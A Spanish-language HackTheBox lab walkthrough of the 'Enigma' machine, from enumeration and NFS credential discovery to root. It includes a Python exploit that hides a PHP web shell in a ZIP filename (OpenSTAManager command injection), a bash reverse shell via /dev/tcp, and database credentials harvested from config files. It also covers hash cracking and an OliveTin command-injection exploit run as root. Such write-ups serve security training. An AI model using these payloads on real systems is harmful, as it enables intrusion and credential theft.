# Enigma - HackTheBox Writeup

## Enumeración

```bash
sudo nmap -p- --open -sS --min-rate 5000 -Pn -vvv -n 10.129.10.175 -oG allPorts

PORT      STATE SERVICE REASON
22/tcp    open  ssh     syn-ack ttl 63
80/tcp    open  http    syn-ack ttl 63
110/tcp   open  pop3    syn-ack ttl 63
111/tcp   open  rpcbind syn-ack ttl 63
143/tcp   open  imap    syn-ack ttl 63
993/tcp   open  imaps   syn-ack ttl 63
995/tcp   open  pop3s   syn-ack ttl 63
2049/tcp  open  nfs     syn-ack ttl 63
35757/tcp open  unknown syn-ack ttl 63
35921/tcp open  unknown syn-ack ttl 63
39877/tcp open  unknown syn-ack ttl 63
48623/tcp open  unknown syn-ack ttl 63
58127/tcp open  unknown syn-ack ttl 63
```

```bash
nmap -sCV -p22,80,110,111,143,993,995,2049,35757,35921,39877,48623,58127 10.129.10.175

PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp    open  http     nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
110/tcp   open  pop3     Dovecot pop3d
|_pop3-capabilities: TOP SASL STLS RESP-CODES CAPA AUTH-RESP-CODE UIDL PIPELINING
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      45830/udp6  mountd
|   100005  1,2,3      48623/tcp   mountd
|   100005  1,2,3      51863/tcp6  mountd
|   100005  1,2,3      55170/udp   mountd
|   100021  1,3,4      33023/tcp6  nlockmgr
|   100021  1,3,4      35757/tcp   nlockmgr
|   100021  1,3,4      50113/udp   nlockmgr
|   100021  1,3,4      59426/udp6  nlockmgr
|   100024  1          32907/udp6  status
|   100024  1          45699/tcp6  status
|   100024  1          58127/tcp   status
|   100024  1          60965/udp   status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
143/tcp   open  imap     Dovecot imapd (Ubuntu)
|_imap-capabilities: more SASL-IR have post-login listed LOGIN-REFERRALS OK Pre-login capabilities ID STARTTLS IMAP4rev1 LOGINDISABLEDA0001 ENABLE IDLE LITERAL+
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
993/tcp   open  ssl/imap Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_imap-capabilities: more SASL-IR have ID LOGIN-REFERRALS OK Pre-login listed AUTH=PLAINA0001 capabilities IMAP4rev1 post-login ENABLE IDLE LITERAL+
995/tcp   open  ssl/pop3 Dovecot pop3d
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_pop3-capabilities: TOP SASL(PLAIN) USER RESP-CODES CAPA AUTH-RESP-CODE UIDL PIPELINING
|_ssl-date: TLS randomness does not represent time
2049/tcp  open  nfs_acl  3 (RPC #100227)
35757/tcp open  nlockmgr 1-4 (RPC #100021)
35921/tcp open  mountd   1-3 (RPC #100005)
39877/tcp open  mountd   1-3 (RPC #100005)
48623/tcp open  mountd   1-3 (RPC #100005)
58127/tcp open  status   1 (RPC #100024)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

Vemos que nos enfrentamos a una máquina linux con un servidor web nginx y varios servicios de correo electrónico (POP3, IMAP) y NFS corriendo. Además, hay varios puertos RPC abiertos que podrían ser interesantes para explorar más adelante.

Nos metemos en http://enigma.htb/ y no vemos nada interesante, también lo he escaneado con gobuster en busca de directorios y no he encontrado nada.

Veamos que hay en el NFS:

```bash
sudo nmap -p111,2049 --script nfs-showmount 10.129.189.180

PORT     STATE SERVICE
111/tcp  open  rpcbind
| nfs-showmount: 
|_  /srv/nfs/onboarding *
2049/tcp open  nfs
```

Vemos que hay un recurso compartido en /srv/nfs/onboarding. Montamos el recurso compartido:

```bash
mkdir nfs
sudo mount -t nfs 10.129.10.175:/srv/nfs/onboarding /home/mmr/Descargas/Enigma/nfs
cd nfs
ls

New_Employee_Access.pdf
```

Abrimos el pdf y vemos que nos da un usuario y contraseña para acceder al correo electrónico:

```
- New Employee System Access
Employee:
Department:
Provisioned by:
Date:
Webmail Access
URL:
Username:
Password:
Kevin Mitchell
Operations
IT Department
2024-03-01
http://mail001.enigma.htb
kevin
Enigma2024!
```

Nos metemos en http://mail001.enigma.htb y vemos un login de Roundcube Webmail.

```
Roundcube is a web-based IMAP email client written in PHP
```

Accedemos con las credenciales `kevin:Enigma2024!`

Vemos el siguiente correo:

```
Hi Kevin,

Welcome to the team! We're thrilled to have you on board at Enigma Corp.

A little about us â€” Enigma Corp is a mid-sized technology and operations firm specializing in infrastructure management and enterprise solutions. We've been growing rapidly over the past few years and we're excited to have fresh talent joining us.

I'm Sarah from the Accounts department. I'll be your point of contact for any finance-related queries during your onboarding period.

We're still finalizing a few of your onboarding details â€” your system access, equipment setup, and department introductions are all being arranged by the IT team. You should be receiving your access credentials shortly via the company shared drive.

In the meantime, don't hesitate to reach out if you have any questions. We want to make sure your first few days are as smooth as possible.

Looking forward to working with you!

Best regards,
Sarah
Accounts Department
Enigma Corp
sarah@enigma.htb
```

El correo nos dice que Sarah es de cuentas y que es nuestro contacto para cualquier consulta relacionada con finanzas durante el período de incorporación. También nos dice que todavía están finalizando algunos detalles de nuestra incorporación, como el acceso al sistema, la configuración del equipo y las presentaciones del departamento, y que deberíamos recibir nuestras credenciales de acceso en breve a través del disco compartido de la empresa.

Si nos intentamos logger con las credenciales `sarah:Enigma2024!` vemos que no funciona. 

Vemos el siguiente correo:

```
Hi Sarah,

Apologies for the delay. I have provisioned your access. Please find the details below:

URL: http://support_001.enigma.htb
Username: admin
Password: Ne3s4rtars78s

Note: I will create a dedicated account for you shortly, for now you can use the admin account to get started.

Regards,
IT Support
Enigma Corp
```

Nos econtramos con un loggin de OSM (Open STA Manager) en http://support_001.enigma.htb. Accedemos con las credenciales `admin:Ne3s4rtars78s`

## Explotación

Buscamos posibles vulnerabilidades en el OSM y encontramos una vulnerabilidad de OS Command Injection in P7M File Processing: CVE-2025-69212 

https://github.com/advisories/GHSA-25fp-8w8p-mx36

```
Attacker creates ZIP with malicious filename
Upload ZIP via importFE_ZIP plugin
Application extracts ZIP and iterates files
For .p7m files, decodeP7M() is called
Malicious filename is injected into exec() command
Arbitrary command executes as web server user
```

Buscamos que exita el plugin `importFE_ZIP` y vemos que efectivamente existe en el OSM.

![alt text](image.png)

Nos metemos a Sales/Sales Invoices y vemos que podemos subir un archivo ZIP. Creamos un archivo ZIP con un archivo .p7m

```python
import zipfile

cmd = "cd files && echo '<?php system($_GET[\"c\"]); ?>' > SHELL.php"
malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'

with zipfile.ZipFile('exploit.zip', 'w') as zf:
    zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
```

Subimos el archivo exploit.zip y vemos que se ha creado un archivo SHELL.php en la carpeta files.

```bash
curl "http://support_001.enigma.htb/files/SHELL.php?c=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Vamos a entablar una reverse shell:

```bash
curl "http://support_001.enigma.htb/files/SHELL.php?c=/bin/bash+-c+'bash+-i+>%26+/dev/tcp/<MI-IP>/4444+0>%261'"
```

## Escalada de privilegios

Hacemos un tratamiento de la TTY:

```bash
script /dev/null -c bash
CTRL+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 40 cols 120
```

Ahora, como usuario www-data vemos que existen los /home de estos usuarios:

```bash
haris  it  kevin  sarah
```

Tras investigar en /var/www/html/roundcube/config/config.inc.php vemos que hay una contraseña de la base de datos:

```php
$config['db_dsnw'] = 'mysql://roundcube:Yo270x26!gTx02@localhost/roundcubemail';
```

Tratamos de logearnos con el usuario `roundcube` y la contraseña `Yo270x26!gTx02` en la base de datos mysql:

```bash
mysql -u roundcube -p'Yo270x26!gTx02' -h localhost

mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| performance_schema |
| roundcubemail      |
+--------------------+

mysql> use roundcubemail;
mysql> show tables;
+-------------------------+
| Tables_in_roundcubemail |
+-------------------------+
| users                   |
+-------------------------+
mysql> select * from users;
```

No vemos nada interesante en la tabla users.

Vemos en /var/www/html/openstamanager/config.inc.php que hay otra contraseña de la base de datos:

```php
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
```

```bash
mysql -u brollin -p'Fri3nds@9099' -h localhost

mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| openstamanager     |
| performance_schema |
+--------------------+
mysql> use openstamanager;
mysql> show tables;
+---------------------------------+
| Tables_in_openstamanager        |
+---------------------------------+
| zz_users                        |
+---------------------------------+

mysql> select * from zz_users;

+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
| id | username | password                                                     | email            | idanagrafica | idgruppo | enabled | created_at          | updated_at          | reset_token | image_file_id | options |
+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
|  1 | admin    | $2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu | admin@enigma.htb |            1 |        1 |       1 | 2026-02-18 19:26:52 | 2026-02-18 19:26:52 | NULL        |          NULL |         |
|  2 | haris    | $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC | haris@enigma.htb |            1 |        5 |       1 | 2026-02-18 20:58:28 | 2026-05-26 11:07:03 | NULL        |          NULL |         |
+----+----------+--------------------------------------------------------------+------------------+--------------+----------+---------+---------------------+---------------------+-------------+---------------+---------+
```

Vamos a intentar crackear la contraseña del usuario `haris` con john the ripper:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt

bestfriends      (?)
```

```bash
su haris
haris@enigma:/var/www/html/openstamanager$ id
uid=1000(haris) gid=1000(haris) groups=1000(haris),100(users)
```

Seguimos indagando lo que puede hacer este user:

```bash
haris@enigma:~$ sudo -l
Sorry, user haris may not run sudo on enigma.

haris@enigma:~$ find / -perm -4000 2>/dev/null

haris@enigma:~$ ss -tunlp
tcp        LISTEN      0           4096                 127.0.0.1:1337                   0.0.0.0:*
```

Vemos un puerto que antes no habíamos visto, el 1337. Probamos a conectarnos a él:

```bash
telnet 127.0.0.1 1337

HTTP/1.1 400 Bad Request
Content-Type: text/plain; charset=utf-8
Connection: close

400 Bad RequestConnection closed by foreign host.
```

Vemos un proceso que nos chiva el nombre del servicio que está corriendo en el puerto 1337:

```bash
/usr/local/bin/OliveTin
```

Teniamos sospechas pues en /var/www existía el directorio olivetin.

```
OliveTin gives safe and simple access to predefined shell commands from a web interface
```

Vamos a ver si podemos encontrar alguna vulnerabilidad en este servicio. Tras investigar un poco encontramos que OliveTin tiene una vulnerabilidad CVE-2026-27626 — OliveTin OS Command Injection

https://github.com/OliveTin/OliveTin/security/advisories/GHSA-49gm-hh7w-wfvf

Usaremos el exploit de https://github.com/0xh7ml/CVE-2026-27626-PoC/blob/main/CVE-2026.27626.py

```bash
haris@enigma:/tmp$ python3 exp.py -u http://127.0.0.1 -p 1337

======================================================================
Command Output
======================================================================
exit status 2

Usage: mysqldump [OPTIONS] database [tables]
OR     mysqldump [OPTIONS] --databases [OPTIONS] DB1 [DB2 DB3...]
OR     mysqldump [OPTIONS] --all-databases [OPTIONS]
For more options, use mysqldump --help
uid=0(root) gid=0(root) groups=0(root)
sh: 1: cannot create /opt/backups/backup.sql: Directory nonexistent
======================================================================
```

Vamos a ver el directorio root y la flag:

```bash
python3 exp.py -u http://127.0.0.1 -p 1337 --cmd 'ls /root'
root.txt

python3 exp.py -u http://127.0.0.1 -p 1337 --cmd 'cat /root/root.txt'
# NOS DA LA FLAG
```

## Conclusión

Hemos conseguido acceso a la máquina explotando una vulnerabilidad de OS Command Injection en el OSM y luego escalando privilegios a root explotando otra vulnerabilidad de OS Command Injection en OliveTin. Hemos encontrado varias credenciales en archivos de configuración y correos electrónicos que nos han permitido avanzar en la explotación.